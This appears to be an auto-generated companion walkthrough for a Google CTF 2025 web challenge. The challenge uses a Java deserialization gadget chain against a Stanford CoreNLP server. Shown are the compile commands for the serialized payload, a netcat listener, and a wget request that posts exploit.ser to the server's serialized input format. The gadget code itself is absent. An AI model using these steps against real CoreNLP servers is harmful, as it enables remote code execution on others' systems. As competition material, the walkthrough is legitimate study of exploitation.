# Solution Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8DDAFCB772AA2CA9`
> Repository: google/google-ctf
> Original path: 2025/quals/web-inspector-gadget/solution/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2025/quals/web-inspector-gadget/solution/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2025
**Difficulty:** 

## Description

see sol.java for Gadget Chain, change IP and port as needed

## Concept

see sol.java for Gadget Chain, change IP and port as needed

## Objective

Reproduce the documented solution for Solution Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Gadget Chain and Make Serilaized Object
- Open Listener and Send Request
- Open Listener and Send Request (command 2)

## Tools

wget, netcat, file

## Phases

### analysis: Write Gadget Chain and Make Serilaized Object

see sol.java for Gadget Chain, change IP and port as needed

**Expected:** javac -cp "CoreNLP-4.5.8/classes:CoreNLP-4.5.8/lib/*" sol.java
java -cp ".:CoreNLP-4.5.8/classes:CoreNLP-4.5.8/lib/*" sol

### analysis: Open Listener and Send Request

Window 1: Window 2:

```bash
nc -lvnp 8000
```

### analysis: Open Listener and Send Request (command 2)

Window 1: Window 2:

```bash
wget --post-file exploit.ser 'localhost:9000/?properties={"inputFormat": "serialized", "inputSerializer":"edu.stanford.nlp.pipeline.GenericAnnotationSerializer"}' -O /tmp/t
```

## Source

- Repository: `google/google-ctf`
- Path: `2025/quals/web-inspector-gadget/solution/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2025/quals/web-inspector-gadget/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
